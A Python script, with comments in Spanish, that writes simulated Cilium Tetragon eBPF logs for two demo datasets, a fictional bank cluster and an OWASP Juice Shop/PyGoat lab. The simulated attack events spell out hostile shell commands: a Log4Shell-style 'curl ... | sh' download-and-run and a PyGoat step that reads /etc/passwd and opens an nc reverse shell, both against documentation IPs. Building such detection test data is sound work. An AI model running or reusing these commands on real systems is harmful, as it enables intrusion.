"""Genera logs eBPF de demostración en el formato JSONL de Cilium Tetragon.

Uso:  python -m app.demo.generate_ebpf        (escribe en app/demo/files/<conjunto>/)

Los logs son simulados pero siguen la estructura real de Tetragon (process_exec, process_kprobe con
security_file_open y tcp_connect, process_exit). La semilla es fija: siempre salen iguales.

- banco-austral: el día 13-10-2026 del prototipo, con el ataque tipo Log4Shell a pagos-api a las 21:47.
- laboratorio-owasp: un día de OWASP Juice Shop y OWASP PyGoat (15-12-2026), con las librerías vulnerables
  reales de los exports de npm audit y pip-audit, y una explotación de deserialización YAML en PyGoat.
Todas las IP externas son de documentación (RFC 5737) y las internas, privadas.
"""

import base64
import hashlib
import json
import random
from datetime import UTC, datetime, timedelta, timezone
from pathlib import Path

FILES = Path(__file__).parent / "files"
CL = timezone(timedelta(hours=-3))  # hora de Chile en verano (para fijar los horarios del guion)


def iso(t: datetime) -> str:
    return t.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond:06d}{(t.microsecond * 7) % 1000:03d}Z"


def hexid(n: int) -> str:
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


class Pod:
    def __init__(self, app: dict, replica: int, started: datetime, suffix: str | None = None):
        self.app = app
        self.name = f"{app['name']}-{suffix or hexid(9)}-{hexid(5)}" if app.get("kind", "Deployment") == "Deployment" \
            else f"{app['name']}-{started.strftime('%Y%m%d%H%M')}-{hexid(5)}"
        self.container_id = hexid(64)
        self.started = started
        self.ip = f"10.{app['subnet']}.{random.randint(2, 250)}.{random.randint(2, 250)}"
        self.node = app["nodes"][replica % len(app["nodes"])]

    def obj(self) -> dict:
        a = self.app
        img = f"{a['image']}:{a['version']}"
        return {"namespace": a["ns"], "name": self.name,
                "container": {"id": f"containerd://{self.container_id}", "name": a["name"],
                              "image": {"id": f"{a['image']}@sha256:{hashlib.sha256(img.encode()).hexdigest()}",
                                        "name": img},
                              "start_time": iso(self.started), "pid": 1},
                "pod_labels": {"app": a["name"], **a.get("labels", {})}, "workload": a["name"],
                "workload_kind": a.get("kind", "Deployment")}


class Proc:
    def __init__(self, pod: Pod, t: datetime, binary: str, args: str, parent: "Proc | None" = None, uid: int = 1001,
                 cwd: str | None = None):
        self.pod, self.t, self.binary, self.args, self.parent = pod, t, binary, args, parent
        self.pid = random.randint(20, 60000)
        self.uid = uid
        self.cwd = cwd or pod.app.get("cwd", "/app")
        raw = f"{pod.node}:{int(t.timestamp() * 1e9)}:{self.pid}".encode()
        self.exec_id = base64.b64encode(raw).decode()

    def obj(self) -> dict:
        shim = base64.b64encode(f"{self.pod.node}:{int(self.pod.started.timestamp() * 1e9)}:1".encode()).decode()
        return {"exec_id": self.exec_id, "pid": self.pid, "uid": self.uid, "cwd": self.cwd, "binary": self.binary,
                "arguments": self.args, "flags": "execve clone", "start_time": iso(self.t), "auid": 4294967295,
                "pod": self.pod.obj(), "docker": self.pod.container_id[:31],
                "parent_exec_id": self.parent.exec_id if self.parent else shim}

    def parent_obj(self) -> dict:
        if self.parent:
            p = self.parent
            return {"exec_id": p.exec_id, "pid": p.pid, "uid": p.uid, "cwd": p.cwd, "binary": p.binary,
                    "arguments": p.args, "flags": "execve clone", "start_time": iso(p.t), "auid": 4294967295,
                    "pod": p.pod.obj(), "docker": p.pod.container_id[:31]}
        return {"exec_id": base64.b64encode(f"{self.pod.node}:{int(self.pod.started.timestamp() * 1e9)}:1".encode())
                .decode(), "pid": 1, "binary": "/usr/bin/containerd-shim-runc-v2"}


class Log:
    def __init__(self):
        self.events: list[tuple[datetime, dict]] = []

    def emit(self, kind: str, proc: Proc, t: datetime, **extra) -> None:
        body = {"process": proc.obj(), "parent": proc.parent_obj(), **extra}
        self.events.append((t, {kind: body, "node_name": proc.pod.node, "time": iso(t)}))

    def exec(self, proc: Proc) -> None:
        self.emit("process_exec", proc, proc.t)

    def exit(self, proc: Proc, t: datetime, status: int = 0, signal: str = "") -> None:
        extra = {"status": status, "time": iso(t)}
        if signal:
            extra["signal"] = signal
        self.emit("process_exit", proc, t, **extra)

    def open(self, proc: Proc, t: datetime, path: str) -> None:
        self.emit("process_kprobe", proc, t, function_name="security_file_open",
                  args=[{"file_arg": {"path": path, "permission": "-rw-r--r--"}}, {"int_arg": 4}],
                  action="KPROBE_ACTION_POST", policy_name="carga-de-librerias", return_action="KPROBE_ACTION_POST")

    def tcp(self, proc: Proc, t: datetime, daddr: str, dport: int) -> None:
        self.emit("process_kprobe", proc, t, function_name="tcp_connect",
                  args=[{"sock_arg": {"family": "AF_INET", "type": "SOCK_STREAM", "protocol": "IPPROTO_TCP",
                                      "saddr": proc.pod.ip, "daddr": daddr, "sport": random.randint(32768, 60999),
                                      "dport": dport, "state": "TCP_SYN_SENT"}}],
                  action="KPROBE_ACTION_POST", policy_name="conexiones-salientes", return_action="KPROBE_ACTION_POST")

    def write(self, path: Path) -> int:
        self.events.sort(key=lambda e: e[1]["time"])
        path.parent.mkdir(parents=True, exist_ok=True)
        with path.open("w", encoding="utf-8") as f:
            for _, e in self.events:
                f.write(json.dumps(e, ensure_ascii=False, separators=(",", ":")) + "\n")
        return len(self.events)


def start(log: Log, pod: Pod, t: datetime) -> Proc:
    a = pod.app
    p = Proc(pod, t, a["binary"], a["args"])
    log.exec(p)
    tt = t + timedelta(milliseconds=40)
    for path in a.get("base_files", []) + a["loaded"]:
        tt += timedelta(milliseconds=random.randint(3, 60))
        log.open(p, tt, path)
    return p


def traffic(log: Log, proc: Proc, t0: datetime, t1: datetime, targets: list[tuple[str, int]],
            every_min: tuple[int, int]):
    t = t0 + timedelta(seconds=random.randint(5, 90))
    while t < t1:
        ip, port = random.choice(targets)
        log.tcp(proc, t, ip, port)
        t += timedelta(seconds=random.randint(every_min[0] * 60, every_min[1] * 60))


# ---------------------------------------------------------------- Banco Austral (13-10-2026)
LIBSSL = "/usr/lib/x86_64-linux-gnu/libssl.so.3"
JAVA_BASE = ["/usr/lib/jvm/java-17/lib/server/libjvm.so", "/usr/lib/x86_64-linux-gnu/libc.so.6", "/etc/resolv.conf"]
NODE_BASE = ["/usr/lib/x86_64-linux-gnu/libc.so.6", "/app/node_modules/express/index.js", "/etc/resolv.conf"]
PY_BASE = ["/usr/lib/x86_64-linux-gnu/libc.so.6", "/usr/local/lib/python3.11/encodings/__init__.py", "/etc/resolv.conf"]
SP = "/usr/local/lib/python3.11/site-packages"
REG = "registry.banco-austral.example"

BANCO = [
    dict(name="pagos-api", ns="pagos", subnet=20, nodes=["aks-pagos-01", "aks-pagos-02"], replicas=2, version="3.4.1",
         image=f"{REG}/pagos/pagos-api", binary="/usr/bin/java", args="-jar /app/pagos-api.jar", base_files=JAVA_BASE,
         loaded=["/app/lib/log4j-core-2.14.1.jar", "/app/lib/spring-beans-5.3.17.jar", LIBSSL],
         targets=[("10.20.3.40", 5432), ("10.20.4.11", 8081)], labels={"servicio": "Pagos"}),
    dict(name="transferencias-worker", ns="pagos", subnet=20, nodes=["aks-pagos-02"], replicas=2, version="2.11.0",
         image=f"{REG}/pagos/transferencias-worker", binary="/usr/bin/java", args="-jar /app/worker.jar",
         base_files=JAVA_BASE, loaded=["/app/lib/log4j-core-2.14.1.jar", "/app/lib/jackson-databind-2.9.10.1.jar",
                                       LIBSSL], targets=[("10.20.3.40", 5432), ("10.20.5.2", 9092)],
         labels={"servicio": "Pagos"}),
    # Binario Go estático: no abre libssl ni la librería x/net (va dentro del ejecutable).
    dict(name="tarjetas-gateway", ns="pagos", subnet=20, nodes=["aks-pagos-02"], replicas=2, version="1.8.3",
         image=f"{REG}/pagos/tarjetas-gateway", binary="/app/tarjetas-gateway", args="--config /etc/gw.yaml",
         base_files=["/etc/gw.yaml", "/etc/resolv.conf"], loaded=[], targets=[("10.20.9.9", 443)],
         labels={"servicio": "Pagos"}),
    dict(name="portal-clientes", ns="canales", subnet=21, nodes=["aks-canales-01"], replicas=2, version="5.2.0",
         image=f"{REG}/canales/portal-clientes", binary="/usr/local/bin/node", args="server.js", base_files=NODE_BASE,
         loaded=["/app/node_modules/lodash/lodash.js"], targets=[("10.20.3.41", 5432), ("10.21.0.15", 3001)],
         labels={"servicio": "Canal digital"}),
    dict(name="api-bff", ns="canales", subnet=21, nodes=["aks-canales-01"], replicas=2, version="1.19.4",
         image=f"{REG}/canales/api-bff", binary="/usr/local/bin/node", args="dist/main.js", base_files=NODE_BASE,
         loaded=["/app/node_modules/lodash/lodash.js", "/app/node_modules/axios/index.js"],
         targets=[("10.20.3.41", 5432), ("10.20.4.10", 8080)], labels={"servicio": "Canal digital"}),
    dict(name="credito-core", ns="credito", subnet=22, nodes=["aks-credito-01"], replicas=1, version="4.0.2",
         image=f"{REG}/credito/credito-core", binary="/usr/bin/java", args="-jar /app/credito-core.jar",
         base_files=JAVA_BASE, loaded=["/app/lib/jackson-databind-2.9.10.1.jar", LIBSSL],
         targets=[("10.20.3.42", 5432)], labels={"servicio": "Crédito"}),
    dict(name="credito-scoring", ns="credito", subnet=22, nodes=["aks-credito-01"], replicas=0, kind="CronJob",
         version="0.9.7", image=f"{REG}/credito/credito-scoring", binary="/usr/local/bin/python3",
         args="-m credito_scoring", base_files=PY_BASE,
         loaded=[f"{SP}/urllib3/__init__.py", f"{SP}/requests/__init__.py", LIBSSL], targets=[("10.20.3.42", 5432)],
         labels={"servicio": "Crédito"}),
    dict(name="onboarding-app", ns="onboarding", subnet=23, nodes=["aks-canales-02"], replicas=1, version="2.3.0",
         image=f"{REG}/onboarding/onboarding-app", binary="/usr/local/bin/python3", args="-m uvicorn main:app",
         base_files=PY_BASE, loaded=[f"{SP}/urllib3/__init__.py", LIBSSL], targets=[("10.20.3.43", 5432)],
         labels={"servicio": "Onboarding digital"}),
]


def gen_banco() -> Log:
    random.seed(20261013)
    log = Log()
    day = datetime(2026, 10, 13, tzinfo=CL)
    def at(h: int, m: int = 0, s: int = 0) -> datetime:
        return day + timedelta(hours=h, minutes=m, seconds=s, microseconds=random.randint(0, 999999))

    end = at(23, 59, 59)
    procs: dict[str, list[Proc]] = {}
    # 02:00 batch de scoring
    cron = next(a for a in BANCO if a["name"] == "credito-scoring")
    pod = Pod(cron, 0, at(2, 0, 3))
    p = start(log, pod, at(2, 0, 3))
    traffic(log, p, at(2, 0, 10), at(2, 18), cron["targets"], (1, 2))
    log.exit(p, at(2, 18, 41))
    # 07:05 despliegue diario: cada app abre sus librerías
    for a in BANCO:
        if a["replicas"] == 0:
            continue
        suffix = hexid(9)
        for r in range(a["replicas"]):
            t = at(7, 5, random.randint(0, 50))
            pr = start(log, Pod(a, r, t, suffix), t)
            procs.setdefault(a["name"], []).append(pr)
            traffic(log, pr, t, end, a["targets"], (4, 9))
    # 14:22 una réplica de pagos-api muere por memoria y la nueva vuelve a cargar log4j
    pagos = next(a for a in BANCO if a["name"] == "pagos-api")
    old = procs["pagos-api"][1]
    log.exit(old, at(14, 22, 7), status=137, signal="SIGKILL")
    t = at(14, 22, 31)
    new = start(log, Pod(pagos, 1, t, old.pod.name.split("-")[-2]), t)
    procs["pagos-api"][1] = new
    # 18:40 script de mantención en onboarding-app (no importa yaml)
    onb = procs["onboarding-app"][0]
    sc = Proc(onb.pod, at(18, 40, 2), "/usr/local/bin/python3", "scripts/limpiar_sesiones.py", parent=onb)
    log.exec(sc)
    log.open(sc, sc.t + timedelta(milliseconds=80), f"{SP}/urllib3/__init__.py")
    log.exit(sc, sc.t + timedelta(seconds=3))
    # 21:47 patrón Log4Shell: la JVM de pagos-api abre LDAP hacia afuera y lanza una shell con curl
    jvm = procs["pagos-api"][0]
    t = at(21, 47, 12)
    log.tcp(jvm, t, "203.0.113.45", 1389)
    sh = Proc(jvm.pod, t + timedelta(milliseconds=900), "/bin/sh",
              "-c curl -s http://203.0.113.45:8000/x.sh | sh", parent=jvm)
    log.exec(sh)
    cu = Proc(jvm.pod, sh.t + timedelta(milliseconds=30), "/usr/bin/curl", "-s http://203.0.113.45:8000/x.sh",
              parent=sh)
    log.exec(cu)
    log.tcp(cu, cu.t + timedelta(milliseconds=12), "203.0.113.45", 8000)
    log.exit(cu, cu.t + timedelta(milliseconds=600))
    log.exit(sh, sh.t + timedelta(seconds=1), status=127)
    return log


# ---------------------------------------------------------------- Laboratorio OWASP (15-12-2026)
JS = "/juice-shop/node_modules"
JUICE = dict(
    name="juice-shop", ns="tienda", subnet=30, nodes=["lab-node-01", "lab-node-02"], replicas=2,
    version="v20.4.0", image="docker.io/bkimminich/juice-shop", binary="/usr/local/bin/node", args="build/app.js",
    cwd="/juice-shop",
    base_files=["/usr/lib/x86_64-linux-gnu/libc.so.6", f"{JS}/express/index.js", f"{JS}/sequelize/lib/index.js",
                f"{JS}/sqlite3/lib/sqlite3.js", "/etc/resolv.conf"],
    # Librerías vulnerables (npm audit real) que el servidor carga al arrancar. Quedan fuera las de desarrollo
    # (@cyclonedx/cyclonedx-npm, glob, minimatch) y las que solo se usan al instalar o por demanda
    # (tar de sqlite3, basic-ftp, @tootallnate/once).
    loaded=[f"{JS}/express-jwt/lib/index.js", f"{JS}/express-jwt/node_modules/jsonwebtoken/index.js",
            f"{JS}/express-jwt/node_modules/moment/moment.js", f"{JS}/jsonwebtoken/index.js", f"{JS}/jws/index.js",
            f"{JS}/base64url/index.js", f"{JS}/sanitize-html/index.js",
            f"{JS}/sanitize-html/node_modules/lodash/lodash.js", f"{JS}/marsdb/dist/index.js",
            f"{JS}/notevil/index.js", f"{JS}/hbs/lib/hbs.js", f"{JS}/crypto-js/index.js", f"{JS}/file-type/index.js",
            f"{JS}/uuid/dist/index.js"],
    targets=[("10.30.0.10", 443), ("10.30.0.20", 6379)], labels={"tier": "frontend"},
)
PSP = "/usr/local/lib/python3.11/site-packages"
PYGOAT = dict(
    name="pygoat", ns="capacitacion", subnet=31, nodes=["lab-node-02"], replicas=1, version="2.0",
    image="docker.io/pygoat/pygoat", binary="/usr/local/bin/gunicorn", args="--bind 0.0.0.0:8000 pygoat.wsgi",
    cwd="/app",
    base_files=["/usr/lib/x86_64-linux-gnu/libc.so.6", f"{PSP}/gunicorn/__init__.py", "/etc/resolv.conf"],
    # Paquetes vulnerables (pip-audit real) que importa la app. black es una herramienta de desarrollo,
    # werkzeug y zipp no se importan al servir peticiones.
    loaded=[f"{PSP}/django/__init__.py", f"{PSP}/sqlparse/__init__.py", f"{PSP}/jwt/__init__.py",
            f"{PSP}/yaml/__init__.py", f"{PSP}/requests/__init__.py", f"{PSP}/urllib3/__init__.py",
            f"{PSP}/idna/__init__.py", f"{PSP}/certifi/__init__.py", f"{PSP}/cryptography/__init__.py",
            f"{PSP}/PIL/__init__.py", f"{PSP}/oauthlib/__init__.py", f"{PSP}/allauth/__init__.py"],
    targets=[("10.30.1.5", 5432)], labels={"tier": "backend"},
)


def gen_lab() -> Log:
    random.seed(20261215)
    log = Log()
    day = datetime(2026, 12, 15, tzinfo=CL)
    def at(h: int, m: int = 0, s: int = 0) -> datetime:
        return day + timedelta(hours=h, minutes=m, seconds=s, microseconds=random.randint(0, 999999))

    end = at(23, 59, 59)
    procs: dict[str, list[Proc]] = {}
    for a in (JUICE, PYGOAT):
        suffix = hexid(9)
        for r in range(a["replicas"]):
            t = at(8, 0, random.randint(0, 40))
            pr = start(log, Pod(a, r, t, suffix), t)
            procs.setdefault(a["name"], []).append(pr)
            traffic(log, pr, t, end, a["targets"], (3, 8))
    # Trabajadores de gunicorn
    master = procs["pygoat"][0]
    workers = []
    for i in range(2):
        w = Proc(master.pod, master.t + timedelta(seconds=1 + i), "/usr/local/bin/python3",
                 f"gunicorn worker [{i + 1}]", parent=master)
        log.exec(w)
        workers.append(w)
    # 12:10 una réplica de Juice Shop se reinicia (actualización de configuración)
    old = procs["juice-shop"][1]
    log.exit(old, at(12, 10, 2), status=0, signal="SIGTERM")
    t = at(12, 10, 20)
    procs["juice-shop"][1] = start(log, Pod(JUICE, 1, t, old.pod.name.split("-")[-2]), t)
    # 16:32 explotación de deserialización YAML en PyGoat: el worker lanza una shell y abre una conexión inversa
    w = workers[0]
    t = at(16, 32, 45)
    log.open(w, t, f"{PSP}/yaml/constructor.py")
    sh = Proc(w.pod, t + timedelta(milliseconds=150), "/bin/sh", "-c cat /etc/passwd; nc 198.51.100.23 4444 -e /bin/sh",
              parent=w)
    log.exec(sh)
    log.open(sh, sh.t + timedelta(milliseconds=20), "/etc/passwd")
    nc = Proc(w.pod, sh.t + timedelta(milliseconds=60), "/usr/bin/nc", "198.51.100.23 4444 -e /bin/sh", parent=sh)
    log.exec(nc)
    log.tcp(nc, nc.t + timedelta(milliseconds=8), "198.51.100.23", 4444)
    log.exit(nc, nc.t + timedelta(minutes=3, seconds=12))
    log.exit(sh, nc.t + timedelta(minutes=3, seconds=13))
    return log


def main() -> None:
    for name, gen in (("banco-austral", gen_banco), ("laboratorio-owasp", gen_lab)):
        out = FILES / name / "ebpf-tetragon.jsonl"
        n = gen().write(out)
        print(f"{out.relative_to(FILES.parent)}: {n} eventos, {out.stat().st_size / 1e6:.1f} MB")


if __name__ == "__main__":
    main()
